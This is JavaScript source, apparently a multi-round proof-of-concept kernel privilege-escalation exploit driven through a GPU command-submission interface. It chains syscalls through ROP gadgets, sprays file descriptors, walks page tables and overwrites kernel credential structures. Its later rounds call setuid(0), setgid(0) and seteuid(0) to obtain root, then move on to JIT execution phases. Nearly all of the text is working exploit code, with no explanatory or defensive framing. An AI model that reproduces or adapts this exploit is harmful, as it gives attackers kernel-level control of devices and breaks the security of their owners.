  q.ptePageLeafVal = 0n; q.ptePageLeafAddr = 0n; q.ptePageLevel = 0; q.ptePagePhys = 0n;
  q.probeFdRet = []; q.testVA = 0n; q.testAlias = 0n; q.testLeafVal = 0n; q.testLeafAddr = 0n; q.testLevel = 0; q.testRead = -1; q.testOk = false;
  q.copyPTEAddr = 0n; q.copyLeafVal = 0n; q.copyPhys = 0n; q.copyOk = false; q.pageCopyOk = false;
  q.newPteTest = 0n; q.newPteS = 0n; q.newPteGpu = 0n; q.gpuMapRet = -1; q.gpuDirectOk = false; q.thrashTries = 0; q.remapRet = []; q.copyPTEValRead = 0n;
  q.vstep = ''; q.vmid = 0; q.vmidRec = 0n; q.vmidRoot = 0n; q.vmidLeafAddr = 0n; q.vmidLeafVal = 0n; q.vmidNewLeaf = 0n; q.vmidPatchRet = -1; q.vmRootEnt = 0n; q.vmPdpEnt = 0n; q.vmPdEnt = 0n;
  p1410 = q;
  globalThis.PROBE_OUTPUTS = [];
  p1410Sync('P1410#', `rounds=${P1410_ROUNDS}|pages=${P1410_PAGES}|dups=${P1410_TOTAL_DUPS}|pre=${P1410_PRE_TOTAL}|post=${P1410_POST_TOTAL}|fakeOff=0x${P1410_FAKE_OFF.toString(16)}`);
}

function p1410S(rax, args, tag) { return { rax, address: native_context.targets.syscall_wrapper, args, tag }; }
function p1410E(tag) { return { address: native_context.targets.errno_fn, args: [], tag: tag || 'errno' }; }
function p1410ReadErrno(v, q) {
  try {
    const epBig = v[q.ridx['errno']];
    if (epBig === undefined || epBig === null) return -1;
    const ep = Number(epBig & 0xffffffffn) + Number((epBig >> 32n) & 0xffffffffn) * 4294967296;
    const eb = read_memory(ep, 4, 'P1410ERR');
    return p1410U32(eb, 0);
  } catch (e) { return -1; }
}
function p1410FgetflExpected(flags) {
  const f = flags >>> 0;
  return (((f - 1) >>> 0) + ((f >>> 18) & 1)) >>> 0;
}

function p1410PushSrc(q, calls, ptr, tag) {
  calls.push(p1410S(478, [q.xferFd, 0, 0], tag + 'Seek'));
  calls.push(p1410S(4, [q.xferFd, ptr, P1410_SZ], tag + 'W'));
  calls.push(p1410S(478, [q.xferFd, 0, 0], tag + 'Seek2'));
  calls.push(p1410S(3, [q.xferFd, P1410_SRC, P1410_SZ], tag + 'R'));
}
function p1410SyncCalls(t, calls, q) { }

function p1410StartWalk(q, label, va) {
  q.walkLabel = label; q.walkVA = va;
  const S = va;
  q.idx = { pml4: Number((S >> 39n) & 0x1ffn), pdpt: Number((S >> 30n) & 0x1ffn), pd: Number((S >> 21n) & 0x1ffn), pt: Number((S >> 12n) & 0x1ffn) };
  q.walkStep = 'pml4e';
  q.dynAddr = BigInt.asUintN(64, q.pml4 + BigInt(q.idx.pml4 * 8));
}
function p1410RecordLeaf(q, entry, level, addr, phys) {
  if (q.walkLabel === 'S') {
    q.pteSVal = entry; q.pteSAddr = addr; q.pteSLevel = level; q.physByte = phys;
    q.dmapAlias = BigInt.asUintN(64, q.dmapBase + phys); q.pageOk = true;
    q.walkStep = 'alias_check'; q.dynAddr = q.dmapAlias;
    return;
  }
  if (q.walkLabel === 'alias') {
    q.aliasLeafVal = entry; q.aliasLeafAddr = addr; q.aliasLeafLevel = level; q.aliasLeafPhys = phys;
    p1410StartWalk(q, 'ptePage', q.pteSAddr);
    return;
  }
  if (q.walkLabel === 'ptePage') {
    q.ptePageLeafVal = entry; q.ptePageLeafAddr = addr; q.ptePageLevel = level; q.ptePagePhys = phys;
    p1410StartWalk(q, 'testVA', q.testVA);
    return;
  }
  if (q.walkLabel === 'testVA') {
    q.testLeafVal = entry; q.testLeafAddr = addr; q.testLevel = level;
    q.testAlias = BigInt.asUintN(64, q.dmapBase + phys);
    q.copyPTEAddr = BigInt.asUintN(64, addr + 0x88n);
    q.dynAddr = q.copyPTEAddr;
    q.walkStep = 'copypte';
    q.phase = 'read_copypte';
    return;
  }
}


function p1410ScanTargets(scan, label, q) {
  const PAY0 = 0x20007ffffffffffn, PAY1 = 0x4000000001fffffn;
  const out = [];
  for (let pg = 0; pg < P1410_PAGES; pg++) {
    const base = pg * P1410_SZ;
    let phase = -1;
    for (let off = 0; off + 0x18 <= 0x2000; off += 8) {
      if (p1410U64(scan.b, base + off + 8) === PAY0 && p1410U64(scan.b, base + off + 0x10) === PAY1) { phase = off % 0x30; break; }
    }
    if (phase < 0) continue;
    const counts = new Map(); let total = 0;
    for (let off = phase; off + 0x30 <= P1410_SZ; off += 0x30) {
      const q8 = p1410U64(scan.b, base + off + 8), q10 = p1410U64(scan.b, base + off + 0x10), fp = p1410U64(scan.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp > 0x1000n && fp < 0xffffffffffffffffn) {
        counts.set(fp.toString(), (counts.get(fp.toString()) || 0) + 1); total++;
      }
    }
    if (total < 30) continue;
    let bestfp = '0', bestcount = 0;
    for (const [k, v] of counts) if (v > bestcount) { bestfp = k; bestcount = v; }
    if (bestcount < 30) continue;
    let s = -1;
    for (let off = phase; off + 0x30 <= P1410_SZ; off += 0x30) {
      if (p1410U64(scan.b, base + off + 8) === PAY0 && p1410U64(scan.b, base + off + 0x10) === PAY1 && p1410U64(scan.b, base + off).toString() === bestfp) { s = off; break; }
    }
    if (s < 0 || bestfp === '0') continue;
    const start = s + 0x30;
    if (start + 43 * 0x30 + 8 > P1410_SZ) continue;
    const cands = [];
    for (let k = 0; k < 49; k++) {
      const num = k * 0x4000 + start - 8;
      if (num >= 0 && (num % 0x30) === 0) {
        const fd = num / 0x30;
        if (fd >= q.firstDup && fd + 43 <= q.lastDup && fd < 16384 && cands.indexOf(fd) < 0) cands.push(fd);
      }
    }
    if (cands.length === 0) continue;
    out.push({ region: label, pg, s, start, fp: bestfp, cnt: bestcount, total, cands });
  }
  return out;
}

function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const q = p1410;
  if (R === 0) {
    const plan = [
      p1410S(5, [q.gcPath, 2], 'open_gc'),
      p1410S(482, [1, P1410_SHMT | P1410_SHMBIG, 0x180], 'shm'),
      p1410S(482, [1, P1410_SHMT, 0x180], 'xfer'),
      p1410S(482, [1, P1410_SHMT | P1410_SHMBIG, 0x180], 'shm2'),
      p1410S(135, [1, 1, 0, q.sv], 'socketpair'),
      p1410S(5, [q.zeroPath, 0], 'open_zero'),
      p1410S(97, [17, 3, 0], 'rtm_socket'),
      p1410E(),
    ];
    q.ridx = {}; plan.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return plan;
  }
  if (R === 1) {
    if (q.stop) return [p1410E()];
    const calls = [];
    calls.push(p1410S(105, [q.rtmFd, 0xffff, 0x20, q.opt, 16], 'rtm_sockopt'));
    calls.push(p1410S(4, [q.rtmFd, q.msg, 0x1f0], 'rtm_write'));
    calls.push(p1410S(240, [q.ts, 0], 'rtm_sleep'));
    calls.push(p1410S(29, [q.rtmFd, q.reply, 0x400, 0x80, 0, 0], 'rtm_recv'));
    calls.push(p1410S(6, [q.rtmFd], 'rtm_close'));
    calls.push(p1410S(480, [q.shmFd, P1410_VPLEN], 'truncV'));
    const rawW = [];
    for (let i = 0; i < P1410_PAGES; i++) {
      rawW.push(t.pop_rax, 4, t.pop_rdi, q.shmFd, t.pop_rsi, q.pat, t.pop_rdx, P1410_SZ, t.syscall_wrapper);
    }
    calls.push({ raw: rawW, tag: 'wAll' });
    calls.push(p1410S(480, [q.xferFd, P1410_SZ], 'truncXfer'));
    calls.push(p1410S(4, [q.xferFd, q.pat, P1410_SZ], 'writeXfer'));
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'seekXfer0'));
    calls.push(p1410S(480, [q.shm2Fd, P1410_VPLEN], 'truncShm2'));
    calls.push(p1410S(477, [P1410_P, P1410_VPLEN, P1410_PROT_R | P1410_PROT_GPU_R, P1410_MAP_PRIVATE | P1410_MAP_FIXED, q.shmFd, 0], 'mmapP'));
    calls.push(p1410S(477, [P1410_DST, P1410_DST_LEN, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R | P1410_PROT_GPU_W, P1410_MAP_PRIVATE | P1410_MAP_ANON | P1410_MAP_FIXED, -1, 0], 'mmapDST'));
    calls.push(p1410S(477, [P1410_CMD, P1410_SZ, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R, P1410_MAP_PRIVATE | P1410_MAP_ANON | P1410_MAP_FIXED, -1, 0], 'mmapCMD'));
    calls.push(p1410S(477, [P1410_SRC, P1410_SRC_LEN, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R | P1410_PROT_GPU_W, P1410_MAP_PRIVATE | P1410_MAP_ANON | P1410_MAP_FIXED, -1, 0], 'mmapSRC'));
    calls.push(p1410S(3, [q.zeroFd, P1410_DST, P1410_DST_LEN], 'zeroDST'));
    calls.push(p1410S(3, [q.zeroFd, P1410_CMD, P1410_SZ], 'zeroCMD'));
    calls.push(p1410S(3, [q.zeroFd, P1410_SRC, P1410_SZ], 'zeroSRC'));
    calls.push(p1410S(3, [q.zeroFd, P1410_COPY, 0x1000], 'zeroCPY'));
    calls.push(p1410S(203, [P1410_P, P1410_VPLEN], 'mlockP'));
    calls.push(p1410S(41, [q.zeroFd], 'dupFirst'));
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 150), tag: 'd1' });
    calls.push(p1410S(4, [q.sv0, q.pm4, P1410_PAGES * 0x1c], 'writeCmdR2'));
    calls.push(p1410S(3, [q.sv1, P1410_CMD, P1410_PAGES * 0x1c], 'readCmdR2'));
    calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBuf], 'submitR2'));
    calls.push(p1410S(240, [q.sleep50, 0], 'sleepR2'));
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 2) {
    if (q.stop) return [p1410E()];
    const calls = [];
    const rawW2 = [];
    for (let i = 0; i < P1410_PAGES; i++) {
      rawW2.push(t.pop_rax, 4, t.pop_rdi, q.shm2Fd, t.pop_rsi, q.pat, t.pop_rdx, P1410_SZ, t.syscall_wrapper);
    }
    calls.push({ raw: rawW2, tag: 'wAll2' });
    calls.push(p1410S(477, [P1410_P2, P1410_VPLEN, P1410_PROT_R | P1410_PROT_GPU_R, P1410_MAP_PRIVATE | P1410_MAP_FIXED, q.shm2Fd, 0], 'mmapP2'));
    calls.push(p1410S(203, [P1410_P2, P1410_VPLEN], 'mlockP2'));
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 240), tag: 'd2' });
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 3 && R <= 7) {
    if (q.stop) return [p1410E()];
    const calls = [];
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 680), tag: 'd' + R });
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 8) {
    if (q.stop) return [p1410E()];
    const calls = [];
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 208), tag: 'dPre' });
    calls.push(p1410S(41, [q.zeroFd], 'dupPreEnd'));
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 9) {
    if (q.stop) return [p1410E()];
    const calls = [];
    // fd17 tail realign: d9a = 96 - firstDup keeps the fd table full at the 4096 page
    // boundary when donors free. Equals 82 at firstDup=14 (unchanged), 79 at firstDup=17.
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, (q.firstDup > 0 && q.firstDup < 96) ? (96 - q.firstDup) : 82), tag: 'd9a' });
    calls.push(p1410S(74, [P1410_P, P1410_VPLEN, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R], 'mprotectCOW'));
    calls.push(p1410S(74, [P1410_P, P1410_VPLEN, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R | P1410_PROT_GPU_W], 'mprotectGPUW'));
    calls.push(p1410S(480, [q.shmFd, 0], 'trunc0'));
    calls.push(p1410S(74, [P1410_P2, P1410_VPLEN, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R], 'mprotectCOW2'));
    calls.push(p1410S(74, [P1410_P2, P1410_VPLEN, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R | P1410_PROT_GPU_W], 'mprotectGPUW2'));
    calls.push(p1410S(480, [q.shm2Fd, 0], 'trunc2'));
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 598), tag: 'd9b' });
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 10 && R <= 14) {
    if (q.stop) return [p1410E()];
    const calls = [];
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 680), tag: 'd' + R });
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 15) {
    if (q.stop) return [p1410E()];
    const calls = [];
    // fd17 tail realign: d15a = 112 - firstDup fills the table at 8192 before the readback
    // grow. Equals 98 at firstDup=14 (unchanged), 95 at firstDup=17.
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, (q.firstDup > 0 && q.firstDup < 112) ? (112 - q.firstDup) : 98), tag: 'd15a' });
    calls.push({ raw: p1410DupRaw(t, q.zeroFd, 41), tag: 'd15b' });
    calls.push(p1410S(41, [q.zeroFd], 'dupEnd'));
    calls.push(p1410S(4, [q.sv0, q.pm4, P1410_PAGES * 0x1c], 'writeCmdR3'));
    calls.push(p1410S(3, [q.sv1, P1410_CMD, P1410_PAGES * 0x1c], 'readCmdR3'));
    calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBuf], 'submitR3'));
    calls.push(p1410S(240, [q.sleep50, 0], 'sleepR3'));
    calls.push(p1410S(4, [q.sv0, q.pm4P2, P1410_PAGES * 0x1c], 'writeCmdR3b'));
    calls.push(p1410S(3, [q.sv1, P1410_CMD, P1410_PAGES * 0x1c], 'readCmdR3b'));
    calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBuf], 'submitR3b'));
    calls.push(p1410S(240, [q.sleep50, 0], 'sleepR3b'));
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 16) {
    if (q.stop || !q.exploitReady) return [p1410E()];
    const calls = [];
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'seekA'));
    calls.push(p1410S(4, [q.xferFd, q.srcBuf, P1410_SZ], 'wA'));
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'seekA2'));
    calls.push(p1410S(3, [q.xferFd, P1410_SRC, P1410_SZ], 'rA'));
    calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'writeCmdWA'));
    calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'readCmdWA'));
    calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'submitWA'));
    calls.push(p1410S(240, [q.sleep50, 0], 'sleepWA'));
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 17 && R <= 64) {
    if (!q.exploitReady) return [p1410E()];
    const ti = R - 17;
    if (!q.targets || ti >= q.targets.length) return [p1410E()];
    const tgt = q.targets[ti];
    const snapOff = P1410_DST + (tgt.region === 'c1' ? P1410_VPLEN : 2 * P1410_VPLEN) + tgt.pg * P1410_SZ;
    const orig = read_buffer(snapOff, P1410_SZ);
    const pb = new Uint8Array(P1410_SZ); pb.set(orig, 0);
    for (let i = 0; i < q.kfakeVals.length; i++) p1410PutU64(pb, tgt.start + i * 0x30, q.kfakeVals[i]);
    write_buffer(q.srcBuf, pb);
    const dstBase = (tgt.region === 'c1' ? P1410_P : P1410_P2) + tgt.pg * P1410_SZ;
    p1410BuildWritePm4(q.pm4WB, P1410_SRC, dstBase);
    const calls = [];
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'seekT'));
    calls.push(p1410S(4, [q.xferFd, q.srcBuf, P1410_SZ], 'wT'));
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'seekT2'));
    calls.push(p1410S(3, [q.xferFd, P1410_SRC, P1410_SZ], 'rT'));
    calls.push(p1410S(4, [q.sv0, q.pm4WB, 0x1c], 'writeCmdT'));
    calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'readCmdT'));
    calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'submitT'));
    calls.push(p1410S(240, [q.sleep50, 0], 'sleepT'));
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 65) {
    const calls = [];
    if (q.exploitReady && q.candFds && q.candFds.length) {
      for (let i = 0; i < q.candFds.length; i++) calls.push(p1410S(92, [q.candFds[i], 3, 0], 'gf' + i));
    }
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 66) {
    const calls = [];
    if (q.exploitReady && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.readSafe && q.twentyTwo) {
      calls.push(p1410S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'credLo'));
      calls.push(p1410S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'credHi'));
      calls.push(p1410S(92, [q.hitFd, 3, 0], 'getflAfter'));
      for (let i = 0; i < 14; i++) calls.push(p1410S(54, [q.hitFd + 22 + i, 0x4004a101, q.drOut + i * 4], 'sr' + i));
    }
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 67) {
    if (q.stop || q.phase !== 'root') return [p1410E()];
    const cred = q.cred;
    const np = new Uint8Array(q.p24Bytes);
    p1410PutU64(np, P1410_FAKE_OFF + 0x00, BigInt.asUintN(64, cred - 0x8n));
    p1410PutU64(np, P1410_FAKE_OFF2 + 0x00, BigInt.asUintN(64, (cred + 4n) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF3 + 0x00, BigInt.asUintN(64, (cred + 8n) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF4 + 0x00, BigInt.asUintN(64, (cred + 0xcn) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF5 + 0x00, BigInt.asUintN(64, cred - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF6 + 0x00, BigInt.asUintN(64, cred - 0x10n));
    p1410PutU64(np, P1410_FAKE_OFF7 + 0x00, BigInt.asUintN(64, (cred + 0x14n) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF11 + 0x00, BigInt.asUintN(64, (cred + 0x5fn) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF12 + 0x00, BigInt.asUintN(64, (cred + 0x60n) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF13 + 0x00, BigInt.asUintN(64, (cred + 0x64n) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF14 + 0x00, BigInt.asUintN(64, (cred - 4n) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF15 + 0x00, BigInt.asUintN(64, (cred + 0x6bn) - 0xbcn));
    p1410PutU64(np, P1410_FAKE_OFF17 + 0x00, cred + 0x4bn);
    q.p24Bytes = np;
    write_buffer(q.srcBuf, np);
    const calls = [];
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'updSeek'));
    calls.push(p1410S(4, [q.xferFd, q.srcBuf, P1410_SZ], 'updWrite'));
    calls.push(p1410S(478, [q.xferFd, 0, 0], 'updSeek2'));
    calls.push(p1410S(3, [q.xferFd, P1410_SRC, P1410_SZ], 'updRead'));
    calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'updCmdW'));
    calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'updCmdR'));
    calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'updSubmit'));
    calls.push(p1410S(240, [q.sleep50, 0], 'updSleep'));
    calls.push(p1410S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'rdUid'));
    calls.push(p1410S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'rdRuid'));
    calls.push(p1410S(54, [q.hitFd + 3, 0x4004a101, q.out3], 'rdSvuid'));
    calls.push(p1410S(54, [q.hitFd + 4, 0x4004a101, q.out4], 'rdRef'));
    calls.push(p1410S(54, [q.hitFd + 6, 0x4004a101, q.out5], 'rdGid'));
    calls.push(p1410S(54, [q.hitFd + 10, 0x4004a101, q.out6], 'rdCrossVal'));
    calls.push(p1410S(54, [q.hitFd + 11, 0x4004a101, q.out7], 'rdCapsLo'));
    calls.push(p1410S(54, [q.hitFd + 12, 0x4004a101, q.out8], 'rdCapsHi'));
    calls.push(p1410S(54, [q.hitFd + 13, 0x4004a101, q.out9], 'rdPreCred'));
    calls.push(p1410S(54, [q.hitFd + 14, 0x4004a101, q.out10], 'rdCross67'));
    calls.push(p1410S(124, [q.hitFd + 5, 0x48], 'svuid48'));
    calls.push(p1410S(183, [0x48], 'seteuid48'));
    calls.push(p1410S(24, [], 'uidA'));
    calls.push(p1410S(25, [], 'euidA'));
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 68) {
    q.lastPhase = q.phase;
    const calls = [];
    if (q.phase === 'root2') {
      const cred = q.cred;
      const np = new Uint8Array(q.p24Bytes);
      p1410PutU64(np, P1410_FAKE_OFF + 0x00, BigInt.asUintN(64, cred - 0x8n));
      p1410PutU64(np, P1410_FAKE_OFF2 + 0x00, BigInt.asUintN(64, (cred + 4n) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF3 + 0x00, BigInt.asUintN(64, (cred + 8n) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF4 + 0x00, BigInt.asUintN(64, (cred + 0xcn) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF5 + 0x00, BigInt.asUintN(64, cred - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF6 + 0x00, BigInt.asUintN(64, cred - 0x10n));
      p1410PutU64(np, P1410_FAKE_OFF7 + 0x00, BigInt.asUintN(64, (cred + 0x14n) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF11 + 0x00, BigInt.asUintN(64, (cred + 0x5fn) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF12 + 0x00, BigInt.asUintN(64, (cred + 0x60n) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF13 + 0x00, BigInt.asUintN(64, (cred + 0x64n) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF14 + 0x00, BigInt.asUintN(64, (cred - 4n) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF15 + 0x00, BigInt.asUintN(64, (cred + 0x6bn) - 0xbcn));
      p1410PutU64(np, P1410_FAKE_OFF17 + 0x00, cred + 0x4bn);
      q.p24Bytes = np;
      write_buffer(q.srcBuf, np);
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'updSeek'));
      calls.push(p1410S(4, [q.xferFd, q.srcBuf, P1410_SZ], 'updWrite'));
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'updSeek2'));
      calls.push(p1410S(3, [q.xferFd, P1410_SRC, P1410_SZ], 'updRead'));
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'updCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'updCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'updSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'updSleep'));
      calls.push(p1410S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'r2Uid'));
      calls.push(p1410S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'r2Ruid'));
      calls.push(p1410S(54, [q.hitFd + 3, 0x4004a101, q.out3], 'r2Svuid'));
      calls.push(p1410S(54, [q.hitFd + 4, 0x4004a101, q.out4], 'r2Ref'));
      calls.push(p1410S(54, [q.hitFd + 6, 0x4004a101, q.out5], 'r2Gid'));
      calls.push(p1410S(54, [q.hitFd + 10, 0x4004a101, q.out6], 'r2CrossVal'));
      calls.push(p1410S(54, [q.hitFd + 11, 0x4004a101, q.out7], 'r2CapsLo'));
      calls.push(p1410S(54, [q.hitFd + 12, 0x4004a101, q.out8], 'r2CapsHi'));
      calls.push(p1410S(54, [q.hitFd + 13, 0x4004a101, q.out9], 'r2PreCred'));
      calls.push(p1410S(54, [q.hitFd + 14, 0x4004a101, q.out10], 'r2Cross67'));
      calls.push(p1410S(124, [q.hitFd + 16, 0x60], 'r2Cap62'));
      calls.push(p1410S(54, [q.hitFd + 12, 0x4004a101, q.out11], 'r2CapHiSet'));
      calls.push(p1410S(124, [q.hitFd, 0], 'r2FchmodGid'));
      calls.push(p1410S(124, [q.hitFd + 5, 0], 'r2FchmodSvuid'));
      calls.push(p1410S(181, [0], 'r2Setgid'));
      calls.push(p1410S(47, [], 'r2Gid1'));
      calls.push(p1410S(43, [], 'r2Egid1'));
      calls.push(p1410S(183, [0], 'r2Seteuid'));
      calls.push(p1410S(24, [], 'r2Uid1'));
      calls.push(p1410S(25, [], 'r2Euid1'));
      calls.push(p1410S(23, [0], 'r2Setuid'));
      calls.push(p1410S(24, [], 'r2Uid2'));
      calls.push(p1410S(25, [], 'r2Euid2'));
      calls.push(p1410S(47, [], 'r2Gid2'));
      calls.push(p1410S(43, [], 'r2Egid2'));
      calls.push(p1410E());
      q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
      return calls;
    }
    if (q.phase === 'restore_targets') {
      if (q.targets && q.restoreIdx < q.targets.length) {
        const tgt = q.targets[q.restoreIdx];
        const snapOff = P1410_DST + (tgt.region === 'c1' ? P1410_VPLEN : 2 * P1410_VPLEN) + tgt.pg * P1410_SZ;
        const orig = read_buffer(snapOff, P1410_SZ);
        write_buffer(q.srcBuf, orig);
        const dstBase = (tgt.region === 'c1' ? P1410_P : P1410_P2) + tgt.pg * P1410_SZ;
        p1410BuildWritePm4(q.pm4WB, P1410_SRC, dstBase);
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rsSeek'));
        calls.push(p1410S(4, [q.xferFd, q.srcBuf, P1410_SZ], 'rsW'));
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rsSeek2'));
        calls.push(p1410S(3, [q.xferFd, P1410_SRC, P1410_SZ], 'rsR'));
        calls.push(p1410S(4, [q.sv0, q.pm4WB, 0x1c], 'rsCmdW'));
        calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'rsCmdR'));
        calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'rsSubmit'));
        calls.push(p1410S(240, [q.sleep50, 0], 'rsSleep'));
      }
      calls.push(p1410E());
      q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
      return calls;
    }
    if (q.phase === 'jit_cred' || q.phase === 'jit_read' || q.phase === 'jit_write' || q.phase === 'kprep' || q.phase === 'jit_exec') {
      if (q.phase === 'jit_cred') {
        try {
          const np = new Uint8Array(q.p24Bytes);
          p1410PutU64(np, q.slotOffs[36], BigInt.asUintN(64, q.curProc + 0x40n - 0xbcn));
          p1410PutU64(np, q.slotOffs[37], BigInt.asUintN(64, q.curProc + 0x44n - 0xbcn));
          q.p24Bytes = np;
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p1410PushSrc(q, calls, q.srcBuf, 'jc');
        calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'jcCmdW'));
        calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'jcCmdR'));
        calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'jcSubmit'));
        calls.push(p1410S(240, [q.sleep50, 0], 'jcSleep'));
        calls.push(p1410S(54, [q.hitFd + 36, 0x4004a101, q.out1], 'jcLo'));
        calls.push(p1410S(54, [q.hitFd + 37, 0x4004a101, q.out2], 'jcHi'));
      } else if (q.phase === 'jit_read') {
        try {
          const np = new Uint8Array(q.p24Bytes);
          const lc = q.liveCred;
          p1410PutU64(np, q.slotOffs[7], BigInt.asUintN(64, lc + 0x68n - 0xbcn));
          p1410PutU64(np, q.slotOffs[8], BigInt.asUintN(64, lc + 0x6cn - 0xbcn));
          p1410PutU64(np, q.slotOffs[9], BigInt.asUintN(64, lc + 0x80n - 0xbcn));
          p1410PutU64(np, q.slotOffs[17], BigInt.asUintN(64, lc + 0x84n - 0xbcn));
          p1410PutU64(np, q.slotOffs[18], BigInt.asUintN(64, lc + 0x88n - 0xbcn));
          p1410PutU64(np, q.slotOffs[19], BigInt.asUintN(64, lc + 0x82n - 0xbcn));
          q.p24Bytes = np;
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p1410PushSrc(q, calls, q.srcBuf, 'jr');
        calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'jrCmdW'));
        calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'jrCmdR'));
        calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'jrSubmit'));
